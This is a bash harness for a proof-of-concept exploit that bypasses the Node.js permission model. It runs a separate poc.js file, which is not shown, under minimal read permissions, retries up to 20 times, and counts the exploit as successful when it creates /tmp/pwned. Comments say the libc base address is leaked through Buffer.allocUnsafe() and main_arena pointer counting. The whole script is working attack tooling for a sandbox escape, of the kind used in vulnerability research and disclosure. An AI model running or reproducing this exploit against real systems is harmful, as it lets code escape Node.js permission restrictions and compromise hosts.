#!/bin/bash
#
# Node.js Permission Model Bypass — minimal permissions
#
# Uses: --permission --allow-fs-read=/exploit/*
# (the minimum needed to load the JS file itself)
#
# No access to /proc, /etc, libc, or any other path.
# libc base is leaked via Buffer.allocUnsafe() + main_arena pointer counting.
#
set +e
NODE="${NODE:-node}"
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
MAX_ATTEMPTS="${MAX_ATTEMPTS:-20}"
PROOF="/tmp/pwned"

echo "=== Node.js Permission Model Bypass ==="
echo "=== Only --allow-fs-read for app directory ==="
echo "Node: $($NODE -v)"
echo ""

export UV_THREADPOOL_SIZE=16
rm -f "$PROOF"
> /tmp/exploit-out.txt

for i in $(seq 1 "$MAX_ATTEMPTS"); do
    printf "attempt %2d/%d → " "$i" "$MAX_ATTEMPTS"

    RC=0
    # Append (>>) not truncate (>) — orphaned child processes may still write
    timeout 30 "$NODE" --permission --allow-fs-read="$SCRIPT_DIR/*" \
        "$SCRIPT_DIR/poc.js" >> /tmp/exploit-out.txt 2>&1 || RC=$?

    case $RC in
        0|99) printf "exit=%d " "$RC" ;;
        134)  printf "SIGABRT " ;;
        139)  printf "SIGSEGV " ;;
        *)    printf "exit=%d " "$RC" ;;
    esac

    # Wait for orphaned child to complete, then check
    sleep 2

    if [ -f "$PROOF" ]; then
        echo "← FILE CREATED!"
        echo ""
        echo "========================================="
        echo "[!] PERMISSION MODEL BYPASSED"
        echo "[!] Only --allow-fs-read for app dir used"
        echo "[!] No /proc, no /etc, no libc access"
        echo "========================================="
        echo "Proof: $PROOF"
        cat "$PROOF"
        exit 0
    fi

    grep "libc base" /tmp/exploit-out.txt 2>/dev/null | tail -1
done

echo ""
echo "=== No hit in $MAX_ATTEMPTS attempts ==="
echo "Try: MAX_ATTEMPTS=50 $0"
exit 1
